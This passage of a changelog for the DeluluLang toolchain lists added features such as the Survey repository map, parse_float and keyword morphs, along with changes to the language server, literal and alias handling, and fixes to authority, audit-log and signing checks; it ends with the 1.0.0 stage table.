  `mod` against the filesystem, a `DLxxxx` against the registry, a quoted count against a recount
  of the tree — and **disagreement is reported, never resolved by picking a winner**.

  It cannot rot. `cargo test --workspace` rebuilds the map and fails if the committed copy is
  behind, naming the first line that differs; five further tests hold it to its own standard,
  including that two builds of the same tree agree. `delulu-survey` depends on no other crate in
  the workspace, deliberately: a map you cannot open while the thing it maps is broken is a map you
  cannot use to fix it. Not to be confused with the **Atlas** (`crates/delulu-atlas`), which maps a
  checked Delulu *program* from compiler facts — the Survey maps the repository that implements it.

  The first run found five things wrong in the repository (all corrected below) and, more usefully,
  five things wrong with itself. Both are recorded in `docs/survey/AUDIT.md`, including the one
  where this audit stated a finding more confidently than it had checked.

- **`parse_float(s) -> Option[Float]`.** DeluluLang had `parse_int` and no way at all to read a
  `Float` out of text — a program could not read a temperature from a file. Found by writing the
  multi-package corpus, which is what a corpus is for.

  It asks **the same function the lexer asks**. Written separately, the obvious implementation would
  have been `s.trim().parse::<f64>().ok()`, which answers `Some(inf)` for `1.0e400` and for the *word*
  `inf` — a data file could then put infinity into a program whose source is forbidden to write it,
  and the language would have had two float rules wearing one name. Additive: no existing program
  changes meaning, and the WASM backend refuses it with the DL1201 it already gives `parse_int`. (D54)

- **The capability corpus has a multi-package tier, and three of its programs are RUN.** `tests/corpus/`
  held seven programs and the tier for multi-module programs held a note and no program. Tier 4 is now
  **four packages, seven modules, dependency depth three, with a diamond**, exercising what only
  appears above single-file size: authority declared per package and joined across the graph, a ceiling
  stated by the consumer rather than claimed by the dependency, and a type that crosses every boundary
  while carrying none. The conformance harness learned the difference between a file and a package, and
  `corpus_cli.rs` asserts the *output* of three programs — because checking clean and working are
  different claims.

  Writing it found four defects, which is the argument for having written it: no `parse_float` (above);
  a public signature may name a type its package does not re-export, and the failure lands on the
  consumer with the error reported inside the dependency's own source (C58); **a multi-package program
  cannot be run at all** — `kind = "bin"` is declarable and unexecutable, true of the shipped
  `examples/greeter/` too (C59); and `let _ = expr` is refused although `_` is a valid match pattern
  (C61). All three are recorded open rather than papered over, and the corpus tier's README says which
  of its claims are compile-time only. (C7, ruling D55)

- **The authority report says when a credential can leave.** A new gated `exposure:` line joins facts
  the report already carried — `Declassify` in the effect row, the secret names, and the reachable
  egress (foreign code, network, files) — into the sentence a human needs *before* deciding whether to
  grant `--grant declassify`. It reports capability, never behaviour, and names the safe case too. No
  authority semantics changed and `--json` is unchanged, because agents could already derive it.
  (C25, ruling D32)
- **A lease token for a dead grant no longer redeems.** `redeem` verified the token's MAC, that the
  bound node existed, and the token's own expiry — never whether the node was *alive*. A token for a
  revoked node redeemed successfully, as did one under a revoked or expired ancestor. Enforcement
  refused the grant afterwards so nothing was authorized, but the redemption wrote an audit record
  reading `decision: "allow"` for a grant an operator had explicitly killed, and stamped the redeemer's
  own text onto the revoked node. (C29, ruling D36)
- **The audit read path no longer presents a broken chain as authentic.** `audit verify` checked every
  hash and link; `audit tail`/`query` checked none. Flipping one record's `decision` displayed the
  forged value with no warning, and corrupting one record into non-JSON made it **vanish from the
  listing** — no gap marker, no error. Reads now verify first, still show the records (an operator
  investigating a tampered log is who most needs to read them), warn that they must not be trusted, and
  exit nonzero; `--json` always carries `chain_verified`. (C30, ruling D36)
- **Delulu Guard gains a `device` class.** `Scopes` has eight dimensions and the Guard enumerated
  seven, because `device` arrived later (RFC 0001 F1) and neither the fixed seven-element mint array
  nor the `_ => None` op map grew with it — neither could fail to compile. Actuation was still gated
  all-or-nothing via `effect:Actuate`, but `device` was the only authority axis with no per-item rules:
  you could not seal a thruster while leaving a status LED at `warn`. Now `device:sat0/thruster →
  sealed` works, with no default rule added (the tier physical actuation deserves is an operator's
  call). `use_axis_class` is exhaustive, so the next op cannot be born ungated in silence.
  (C31, ruling D37)
- **Surface-syntax morphs — write DeluluLang's keywords in your own language, or an AI's.**
  `delulu morph list | info | check | render`, a `//! morph: <id>` file pragma read by `check`, `run`,
  `authority`, and `fmt`, and two working morphs: `morphs/zh-CN-keywords.toml` and
  `morphs/compact-ai.toml`. A program whose keywords are `函数`/`令`/`如果` is the *same program* — same
  AST, same authority, byte-identical reports — because conversion happens at exactly two edges and
  everything downstream sees canonical. Chinese, emoji, Cyrillic, Greek, and mixed-script surfaces all
  round-trip byte-identically. Identifiers, string literals, and comments are never morphed.

  Refusals: **DL1710** (not bijective), **DL1711** (an alias is another keyword's canonical spelling),
  **DL1712** (alias is not one token, including bidi controls), **DL1713** (not a renameable keyword),
  **DL1714** (morph not installed — never a silent fallback). DL1711 did not exist in the spec's law:
  `let = "fn"` satisfied every stated rule while producing a file where the word `fn` means `let`, and
  a surface that lies to a reviewer is the same class of attack as a bidi control.

  No token-savings number is claimed for the compact profile — savings are tokenizer-specific, so
  measure with your own before adopting it. Not built, and listed in the spec header rather than
  implied: plugin-delivered morphs, per-reader LSP view morphs, and morph-aware *package* builds (a
  package's `src/` must be canonical). (C22, ruling D35)
- **Licensing, and the terms of use.** `LICENSE` (Apache-2.0), `NOTICE`, `TRADEMARK.md`, and
  `GOVERNANCE.md`. Until this landed, default copyright meant nobody could legally use DeluluLang at
  all. Derivatives must use a different name; Jesse Sunil is the original creator. (C9, ruling D27)
- **A gate that runs the Book's samples.** The sample gate checked and never *ran*, which is how a
  named function used as a value (`apply(double, 21)`) type-checked and then faulted at run time.
  (C13, ruling D25)

#### Changed

- **The language server accepts incremental edits** (`textDocumentSync: 2`): a keystroke sends the
  range it touched instead of the whole file. A change carrying no range still replaces the
  document outright, so every full-sync client keeps working untouched and a client that loses
  track can resynchronise by sending one.

  Applying ranges is where servers quietly corrupt their copy of a file, so the test does not
  check the edits individually — it applies a sequence and requires the server to say the same
  things about the result as about a second document opened with that text in one go. The first
  version of that test **passed against a deliberately byte-indexed implementation**: it put the
  multi-byte character in a comment, and `// λ ok` and `//  okλ` have the same start and the same
  UTF-16 length, so every derived artifact matched while the two documents differed. The edits now
  land in a test block's name, which `documentSymbol` echoes verbatim — `test "ABCDλ"` where
  `test "λABCD"` was meant is caught, and the same ranges that hid it are still reported.

  Malformed ranges are normalised rather than trusted. An inverted range used to kill the process
  outright — observed as the client seeing the server hang up mid-session — and a language server
  that dies on one bad message takes the whole editing session with it.

- **The language server checks a document once per edit, not once per question.** Every provider
  used to call `check_source` itself, so a `references` request across four open documents ran four
  full type-checks, the `rename` that followed ran eight more, and the next keystroke started over.
  Measured on the suite's own fixture: ten read-only requests over four documents cost **962 ms
  against a 30 ms single-edit baseline — 32× — and now cost a fraction of one.**

  The analysis lives **inside the document record**, not in a cache beside it. That is the whole
  design: a side cache has to be kept in step with the documents by hand, and the first draft —
  keyed by a per-document version counter — had exactly the bug that shape invites. The counter
  restarted at 1 when a document closed, so reopening a file that had changed on disk in between
  matched the entry belonging to its *previous* incarnation and served an analysis of text that no
  longer existed. Both failure directions are now fenced by tests that were observed to fail
  against the code they describe. The compiler remains the sole source of truth; only how often it
  is asked changed, never what it answers.

- **A numeric literal that is not the value you wrote is refused, in both columns.** The lexer has
  always rejected an integer literal too large for `Int` — "no automatic promotion, because a silent
  widening is a silent change of meaning" — and accepted `1.0e400`, which becomes `inf`. Same defect,
  opposite answers, twelve lines apart. `f64::from_str` does not fail on a magnitude it cannot hold: it
  saturates to infinity **and flushes to zero**, and the underflow half is the worse one — where `inf`
  announces itself downstream, a silently-zeroed gain makes a control law quietly do nothing while
  every value on the way looks ordinary.

  Both are now **DL0104**. A literal written as zero is still zero (`0.0e-400` is accepted) and a
  **subnormal is accepted** — it loses precision but keeps its magnitude, which is what the rule is
  about. Infinity remains reachable by computing it (`1.0 / 0.0`); it just cannot be spelled as a
  finite number. **This rejects programs that previously compiled**, which is why it is a change and
  not a fix. (C17, ruling D54)

- **`type Meters = Int` is now an alias, not a one-variant sum.** The right-hand side of `type X = …`
  was read as a sum whenever it was a bare identifier, which declared a *constructor* named `Int` —
  so `fn g() -> Meters { Int }` type-checked — and meant **no alias to a bare type name could be
  written at all** (`type Meters = (Int)`, parenthesised, was the only spelling that reached the alias
  production). A variant list is now signalled syntactically and only by `(` or `|`: `type E = A | B`
  and `type P = Data(Int)` are sums, a single field-less variant is `type U = Nothing()`, and
  everything else is an alias. The rule does not consult name resolution, so the grammar stays
  context-free. No program in this repository changes meaning. (C28, ruling D46a)

  **Compatibility:** a `type E = A` intended as a one-variant sum now declares an alias to a type
  named `A`, and errors if no such type exists. Write `type E = A()`.
- **A multi-line list no longer needs a trailing comma.** All four spellings now parse — one line or
  many, trailing comma or not — in every bracketed list: record type bodies, record literals,
  parameter lists, argument lists, list literals, generics, generic arguments and variant fields.
  This was never a design decision: a newline inserts a statement terminator only after a token that
  can end a statement, and a comma cannot, so `a,\n)` always parsed while `a\n)` did not — one
  terminator, unskipped before the closing bracket. `match` arms already accepted both forms, so this
  also removes an inconsistency between one list and every other. (C47b, ruling D46d)
- **A compute grant now survives crossing into an actor.** A `Root` slice silently lost its
  `computes` at an actor boundary while `actuators` and `sensors` crossed — an omission from phase
  10h rather than a safety position, since actuation moves physical machines and the compute envelope
  bounds its holder exactly as an actuator envelope does. Every `Root` authority dimension now
  crosses. (C35, ruling D46b)
- **The normative grammar now describes the language the toolchain actually implements.** Every
  comma-separated bracketed list requires a trailing comma when it spans lines (`match` arms
  excepted), and §3 of the Stage-1 specification said the opposite in both directions at once: it
  marked the comma optional where the parser demands it, and omitted it entirely from parameter lists,
  call arguments, record literals and list literals — which the parser accepts and which **`delulu
  fmt` emits**. An independent implementation written from the specification would have rejected every
  formatted file containing a wide list. The newline rule is now stated normatively, since an EBNF
  with no `NEWLINE` terminal cannot express it. Whether the parser *should* require that comma is a
  language-surface question and is left open. (C47, ruling D44a)
- **Checking a record-heavy program is no longer quadratic.** A function reading N fields of an
  N-field record deep-copied the whole type definition once per access — N² field-entry clones. One
  2000-field record took **632 ms** to check, against 173 ms for a 40,046-line file five times its
  size. Now ~42 ms, a 15× improvement, with the remaining O(fields × accesses) scan published with its
  measured curve rather than left to be discovered. (C48, ruling D44b)
- **An approved `deploy plan` now states which authority dimensions it compared.** The verdict said
  `approved — N service(s) within <env>'s authority ceiling` and `--json` said `"approved": true`, while
  the command compares the **effect** ceiling and nothing else — one authority dimension of nine, a
  scope recorded honestly in the source since the command shipped but absent from the verdict a reader
  acts on. Now `EFFECT ceiling`, with `compared` / `not_compared` on both the human and `--json`
  surfaces so an agent is told what a human is told. The verdict remains the last human line. (C45,
  ruling D43g)
- **Both engines now report the same fault.** Divide-by-zero was `DL0902` on the interpreter and a
  generic `DL0904` on the WASM backend; overflow likewise; and a deep recursion printed **16,326
  lines** of guest backtrace instead of one `DL0905`. The differential fuzz harness had been blind to
  all of it, because it counts any `(Err, Err)` pair as agreement without comparing the faults. Stage
  3's invariant 15 is also reworded to what is true and testable — identical stdout, exit codes, and
  fault *codes*, never byte-identical stderr — with the one residual divergence named rather than
  hidden. (C20, ruling D29)
- **A foreign signature's alias refusal now teaches.** `type Meters = (Int)` in a `foreign` block is
  still refused, deliberately: both engines share one lowering that matches signature types by name
  and cannot see module aliases, so expanding aliases in the checker alone would be an ABI confusion
  waiting to happen. The message now names the target and offers the exact edit; an alias expanding to
  a function type is reclassified to **DL1302** (rule R-6a). (C24, ruling D31)

#### Fixed

- **"Go to definition" could land in a different file after a server restart.** The search for a
  name across open documents iterated a `HashMap` and took the first match. `HashMap` ordering
  varies between processes, so with five open files declaring the same name the answer was
  whichever one the hash seed happened to yield — observed returning `d.delulu` where it must
  return `a.delulu`. An answer a tool depends on must not depend on a hash seed, least of all for
  the population this language is aimed at, which cannot notice that yesterday's answer differs
  from today's. The order is now: **this document first, then sorted by URI.** The first half is a
  correctness improvement in its own right — a name your own file declares should resolve to your
  own file, not to an identically named one somewhere else.

- **A security-relevant version pin rested on a premise that had stopped being true.** The exact
  pins on the two post-quantum crates (`=0.1.1`, `=0.3.2`) were justified in
  `crates/delulu-runtime/Cargo.toml` by "`Cargo.lock` is gitignored in this repo" — but the
  lockfile has been tracked since D19c, and `.gitignore` says so explicitly. A live comment and a
  live ignore-file contradicted each other, and the wrong one was the one governing how an
  unaudited lattice implementation is allowed to change. The pins stand, for a reason that outlived
  the one originally given: a lockfile binds *this* build, while a `=` requirement binds every
  consumer and survives `cargo update`. Found by the Survey.

- **Numbers on the front door had drifted 14%, and the repository's own map showed five of twelve
  crates.** `README.md` and `HARDENING_CAMPAIGN.md` both claimed ~82,000 lines of Rust across 175
  files (actually ~94,000 across 194), and `README.md` reported a suite that had grown from 1,190
  tests to 1,361. Separately, `docs/REPOSITORY_STRUCTURE.md` §2 drew the Stage-1 five-crate spine
  under the heading "Crate dependency graph" — `delulu-broker`, `delulu-atlas`, `delulu-wasm` and
  the rest appeared nowhere. The C5 re-synchronization had re-checked §1 against the tree and left
  §2 alone, which is how a map rots: in the section nobody re-reads. Sizes are now recounted from
  the tree on every build and §2 points at the generated graph. Also corrected: `docs/for-agents.md`
  advertised `"delulu_version": "0.1.0"` on the page that calls itself part of the stability
  contract, while the CLI emits `1.0.0`.

- **A package whose public signature named a type it did not re-export blamed the wrong file, in the
  wrong package, for the wrong reason.** It built clean on its own; consuming it produced **25 errors
  at 14 locations**, most of them inside the *dependency's* source insisting a type was "not a type"
  in a file where that type is plainly in scope. Nothing anywhere said what was actually wrong.

  A signature is lowered in the scope of whoever **imports** it, so those reports are now collapsed
  into one diagnostic at the import that brought the signature in, naming the missing types, the
  module that declares them, and both ends it can be fixed from. In a module's own file the error
  stays exactly where it is and only gains the answer. A plain misspelling gains nothing, because it
  has no true advice to add — a diagnostic that is confident and wrong is worse than one that is
  terse. Duplicates are gone too: a diamond used to report the same sentence about the same span up
  to four times. 25 errors became 15, and a test applies the printed advice and requires the result
  to build clean.

  The tempting fix — Rust's private-in-public rule, refusing the `pub fn` where it is written — was
  measured against the shipped corpus and **rejected**: three tier-4 modules legitimately name a type
  behind a plain `import`, and that rule would have outlawed the diamond the tier exists to
  demonstrate. The rule was never wrong; only the report was. (D65, closing C58)

- **Every diagnostic that mentioned one of your types printed a number instead of its name.**
  `expected T11, found T12`, where the truth was `Verdict` versus `Status`. `Record` and `Sum` store
  an index into the declaration table, and the printer had no table — so the message named the shape
  of a disagreement and hid its content. It was not a corner case: it was every user-declared type,
  in every message, plus three surfaces nobody had connected to it — the **LSP hover**, the **REPL**,
  and **`interface.json`**, the machine-readable artifact whose whole purpose is letting an agent
  introspect a dependency without reading its source, and which published `"type": "fn(T9) -> Float"`.

  `Display for Type` is **deleted** rather than repaired: rendering a type now requires supplying the
  names, so no site can omit them by forgetting — that is what surfaced all 22 sites, three of which
  nobody would have gone looking for. Where no table exists (the plugin loader reports on types
  recovered from a DIR) a type renders `<type #11>` — not better information, but honest, because
  `T11` is spellable by an author and reads as an answer. `api_row_hash` is computed from the AST, so
  the corrected `interface.json` left every hash byte-identical and no lockfile moved.

  Recorded rather than quietly fixed: the ledger had carried this as **"does not reproduce"**. It
  reproduced on the first try. The re-test that cleared it had used `Int` and `Str` — the two shapes
  that print themselves and so could never have failed. (D64, closing C12)

- **`delulu authority` could not read a `.dwx` — the format you actually ship.** The artifact carries
  its own authority manifest, and `delulu run` reads it, verifies it and announces the effects.
  `delulu authority` on the same file fell through to the source loader and printed `stream did not
  contain valid UTF-8`; so did `check`, `why` and `atlas`. The manifest was always there — nothing
  asked it.

  `authority <file>.dwx` now reports it through the **same** `read_and_verify` the runner uses, so the
  review surface cannot vouch for bytes the runtime would refuse (a witness flips one byte and requires
  DL1202 from both). The report is labelled a compiled artifact and states what it therefore cannot
  tell you — no per-function purity, no `why` chain, because those need source. `check`/`why`/`atlas`
  now name what the file is and point at the two commands that can read it, detecting it by content
  (`\0asm`) rather than extension. And `delulu fmt notes.txt` no longer reports "reformatted 0 file(s)"
  and exits 0 on a file it silently ignored. (C65, C66, ruling D59)

- **The authority report was unreadable on a large program, and the Book's example gate counted instead
  of compiling.** On a 24,630-line program the report correctly proved **2,536 of 2,539 functions pure**
  and then printed all 2,536 names on one line of 28,242 characters, burying the six lines a reviewer
  opened it for. D38 had already ruled this shape for diagnostics — bounded for the human, complete for
  the machine — and the review surface never got it. Now 40 names plus the count, 912 bytes, with
  `--json` unchanged and complete.

  Separately, `every_book_code_block_has_a_checked_sample` asserted that the *number* of code blocks
  equals the number of sample files and never compared their contents: 0 of 10 blocks were slices of any
  sample. The consequence was in the worst chapter for it — 14, "Real adoption means calling C and
  Python" — which taught `root.foreign[mathlib](root.foreign_load())?`. That does not compile: `Root`
  has no field `foreign`, and the lib type is inferred from an annotated parameter because the grammar
  has no method type-argument syntax. The sample backing it held only the `foreign` declaration, with no
  call site. The chapter's block is now a literal slice of a sample that compiles on every run and was
  executed against the real Windows C runtime, and a correspondence gate holds it there. (C67, C68,
  ruling D60)

- **The Book credited two-engine parity to a fuzzer that cannot run the second engine, at 25× the
  real number.** Chapter 9 said parity was "enforced by a differential fuzzer running tens of
  thousands of programs on both engines" and that "two independent implementations agree on 50,000
  random programs". The generative two-engine sweep runs **2,000** programs, all inside the WASM
  fragment, and `delulu-fuzz` — the crate actually named the differential fuzz harness — depends on
  `delulu-check` and `delulu-runtime` and cannot run the WASM backend at all.

  The chapter also never said the WASM backend is a **fragment**. It is, deliberately and safely:
  outside it a program is refused as **DL1201** and falls back to the interpreter rather than
  miscompiling, and `STAGE3_SPECIFICATION.md` has always said so. Measured, **6 of 19 entry-point
  programs** in the corpus and examples compile to WASM — `.len`, `.trim`, `.split`, `.narrow`,
  `.fs_write`, embedded Python and non-`Int` actor state are all DL1201, so **none of the Book's own
  guide chapters build to a `.dwx`**. If you are writing ordinary DeluluLang you are on the
  interpreter, and the chapter now says that in those words.

  What `delulu-fuzz` does prove is stronger than the claim it was attached to: for every accepted
  program, the observed runtime effects are a subset of the effect row the checker computed for
  `main` — the executable Effect-Soundness theorem. The better evidence had been credited to the
  weaker claim. Two gates now hold the prose to the code: one reads the parity harness's loop bound
  and requires the Book to match it, one asserts `delulu-fuzz`'s dependency list. (C63, ruling D58)

- **The interpreter's recursion bound is now part of the API, so embedding is a contract rather than a
  trap.** `delulu-runtime` capped recursion at 10,000 calls and reported DL0905 — but only if the native
  stack outlasted the bound. The `delulu` CLI reserves 512 MiB for exactly that reason; an embedder got
  no such thread, so on Rust's ~2 MiB default the guard was never reached and the process died of a
  stack overflow instead. `Interp::with_max_depth` lets an embedder pick a bound their stack can hold,
  and `DEFAULT_MAX_DEPTH` / `STACK_BYTES_PER_DEPTH` publish the relationship. The default is unchanged.

  The per-frame cost was measured rather than assumed: **80 KiB of native stack per unit of depth in a
  debug build** (16 KiB and 40 KiB both overflow). The previously recorded figure — "10,000 frames need
  more than 16 MiB" — is true but roughly an order of magnitude below the real cost, and taking it
  literally would have advised an embedder into the crash this contract prevents. (C21, ruling D51)
- **A type alias is now checked where it is written.** `type Meters = Metres` — a typo — used to check
  clean, with the "unknown type" error arriving only at a use site; in a library whose own code never
  uses the alias, that error landed on a consumer who did not make the mistake. Alias targets are now
  resolved at their declaration. Forward references still work (the pass runs once the whole module's
  type names are known), and so do long chains and generic aliases. (C53, ruling D47b)
- **`delulu authority` can now report on a package that has dependencies.** It ran the single-package
  loader while `build`, `check`, `lock` and `authority --diff` all resolve the dependency graph, so
  every package with a dependency was refused with DL0303 ("unknown module") while `build` on the same
  directory succeeded — making the review surface unusable for a monorepo, which is exactly where the
  supply-chain question lives. A `delulu.toml`'s presence now selects the loader, so a plain directory
  of modules still works: `resolve_workspace` requires a manifest, and routing everything through it
  would have traded this bug for that regression. No-dependency reports are byte-identical to before,
  on both surfaces. A library package with no `fn main` is now named after its package rather than the
  placeholder `package`. (C51, ruling D45a)
- **`--json` now emits exactly one object, including on failure.** `docs/for-agents.md` promised
  *"Every `--json` command emits one object"*; on a usage or I/O error — a missing argument, an
  unreadable path, a malformed flag — essentially every subcommand printed a human sentence to stderr
  and exited nonzero with **zero bytes on stdout**. Any programmatic caller got an exit code and nothing
  to parse. Enforced now in one wrapper around the whole dispatch rather than at ~161 individual exit
  sites, with a fallback envelope that sets `summary.errors = 1` and invents no DL code. The gate
  asserts *exactly* one object, which is how it caught the mirror defect twice (`test` and `deploy`
  already printed a report, so the fallback made two). (C2, ruling D38)
- **A 10 KB source file no longer produces 76 MB of diagnostics.** Every diagnostic quoted its whole
  source line, and a 5000-deep field chain is one 10 KB line with ~5000 errors against it — 76,518,387
  bytes in 14.2 seconds. Quoted lines are now windowed to 160 characters around the span, and the human
  render caps at 50 diagnostics with a note stating how many were withheld. `--json` stays uncapped
  because it is a contract to report every diagnostic. Now 23,530 bytes in 0.125 s — a 3,252×
  reduction. (C32, ruling D38)
- **`deploy` and `fleet` are in `--help`.** Both were working top-level subcommands that `--help` never
  listed, which is why a CLI sweep could not find them — and `deploy` was double-emitting JSON on its
  refusal paths. A gate now asserts every dispatched subcommand appears in `--help`, because an
  undocumented command is a command nothing sweeps. (C33, ruling D38)
- **The conformance coverage law now checks that a witness exercises its anchor.** It verified a witness
  test existed and was not `#[ignore]`d, and stopped there — so repointing a rejecting witness at a real
  but unrelated test left the gate reporting **100% coverage** while nothing produced that diagnostic. A
  rejecting witness must now name the code it witnesses; 108 of 109 already did. Accepting witnesses are
  deliberately exempt (they prove a code does *not* fire). (C37, ruling D42)
- **An unsigned artifact and a badly-signed one are different codes.** Both reported DL1705, "signature
  verification failed" — untrue for an unsigned artifact, since nothing was verified. Unsigned is now
  **DL1511**. The distinction is load-bearing: no signature is a policy question, a signature that fails
  to verify is an attack indicator. The project had already ruled this (Stage-6 deviation 8) and the
  plugin path implemented it; only the detached path did not. (C38, ruling D42)
- **`DL0907` describes what it actually covers.** Titled "match reached no arm" while being raised for an
  unbound name, `?` on a non-Result, an assignment to a non-record, an unknown function, and more — so
  `delulu explain DL0907` told readers something false about their own program. It now names the class,
  with the `match` case as the canonical example. (C14, ruling D42)
- **`delulu fmt` no longer merges comment paragraphs.** A blank line between two comment paragraphs was
  deleted, joining them into one block. Neither formatter law could catch it: the identity law's comment
  projection is each comment's text and own-line flag in order, and a merge changes none of those — only
  the spacing *between* comments, which is the part carrying the author's structure. Runs of blank lines
  still collapse to one, and a trailing comment does not create a false paragraph break. (C15, ruling D41)
- **`atlas --format mermaid` now says what it leaves out.** It renders a module-level overview — 3 nodes
  for a graph with 12 — and said so only in a design addendum, while the diagram itself gets pasted into
  READMEs and agent context far from any documentation. A reader could reasonably conclude the program
  had no functions and no effects. The diagram now declares its scope inline, and `--help` does too.
  (C36, ruling D41)
- **Root authority can no longer narrow silently across an actor boundary.** `RootMsg` is a
  hand-written enumeration of what a `Root` carries to an actor, and Stage 10 phase 10h added
  `computes` without extending it — so an actor holding a Root slice lost compute authority and nothing
  said so. Fail-closed, but an omission rather than a decision. A gate now reads both struct definitions
  from source and fails if any dimension neither crosses nor is explicitly listed as withheld, telling
  the maintainer to *decide* rather than to append. Whether `computes` should cross is a capability
  question left to the owner; the restrictive reading stands. (C35, ruling D40)
- **A plugin manifest can no longer declare authority the plugin model cannot confer.** `device`,
  `foreign_c`, and `foreign_python` are hard-coded empty for plugins by design, but a manifest that
  *declared* one had it silently dropped — so the artifact loaded clean while advertising a ceiling it
  did not have, and anyone reading that manifest was told the plugin could reach a device it can never
  reach. Refused now (**DL1508**), naming the dimension; an empty list stays legal because it claims
  nothing. Not exploitable — the drop was toward less authority — but the same defect as C23's inert
  declarations. (C34, ruling D39)
- **A build that checked nothing reported success.** A package whose sources sat beside `delulu.toml`
  instead of under `src/` printed `built clean (1 package(s), 0 module(s))` and exited 0 — a green
  build of an empty program, and a green CI gate with it. It now refuses, on the same posture as the
  deferred-git-dependency gate: a check that could not run must never report success. The closing
  `0 error(s)` line, which read as success beside a nonzero exit, now states the actual reason.
  (C26, ruling D33)
- **Naming a directory where a file belongs gets a sentence, not an OS error code.** `delulu run <dir>`
  reported `Access is denied. (os error 5)` on Windows (and `Is a directory` on Linux) — differently
  misleading on each platform, for a mistake that is natural because `build` *does* take a directory.
  (C27, ruling D33)
- **A user function no longer loses silently to a prelude builtin.** Declaring `fn parse_int` was
  accepted and then never called; the only symptom was a type error at some distant call site naming a
  type the author never wrote. Now **DL0302** where the collision is caused. (C11, ruling D25)
- **The front door was false.** A v1.0.0-tagged tree said "Stage 1 — under construction" and told
  readers to `rustup default stable` against a toolchain pinned to 1.96.1. (C4/P1, ruling D25)

#### Known limitations (unchanged by this campaign — see `HARDENING_CAMPAIGN.md` §5)

- **macOS has never been executed.** Windows and Linux are verified green on every commit; there is no
  macOS hardware, so no claim is made. `docs/design/CROSS_PLATFORM_VERIFICATION.md` has the detail.
- **Surface-syntax morphs do not exist.** `docs/design/SYNTAX_MORPH_SPEC.md` is a complete normative
  spec with no implementation; its header previously claimed otherwise. Human-prose *locales* are
  fully built (`delulu locale`). (C22)
- **`type A = B` is ambiguous** in the normative grammar and resolves silently to a single-variant sum,
  so no alias to a bare type name can be written. The disambiguation rule is a public-specification
  decision reserved to the owner. (C28)
- **`ForeignCall` remains an enumerated hole** in the proof rather than a closed one; the language
  bounds foreign *reachability*, never foreign *behaviour*.
- **No driver for any real device ships in-tree**, certification is none under every regime, and
  RFC 0001's comment period is open until 2026-08-05 with two recorded process deviations against it.

---

## [1.0.0] — 2026-07-20

First release. Ten stages, built in order, each against a committed specification:

| Stage | Name | What it added |
|---|---|---|
| 1 | Skeleton | grammar, types, effect rows, capabilities, zero ambient authority |
| 2 | Provenance | packages, dependency authority, the semver-authority law, lockfiles |
| 3 | Containment | the WASM backend and engine parity (invariant 15) |
| 4 | Foreign | C and embedded-Python interop behind a capability-gated fence |
| 5 | Custody | the broker, delegation, revocation, foreign workers, Delulu Guard |
| 6 | Live | plugins, hot load, the `Verified`/`Contained` classes |
| 7 | Concurrent | actors, `Async`, reference capabilities |
| 8 | Surface | LSP, `fmt`, the Atlas code+authority graph, locales |
| 9 | Delulu | release integrity, the conformance coverage law (invariant 42) |
| 10 | Industrial | devices, actuation envelopes, broker federation, adapters |

Full per-stage history, including every deviation ruling, is in `docs/design/STAGE<n>_BUILD_ORDER.md`.
Post-release rulings D19–D23 (device-scoped delegation, broker federation, the first hardware adapter)
are recorded in `STAGE10_BUILD_ORDER.md`.

> The 1.0.0 tag is **local only**. This repository has never been pushed.
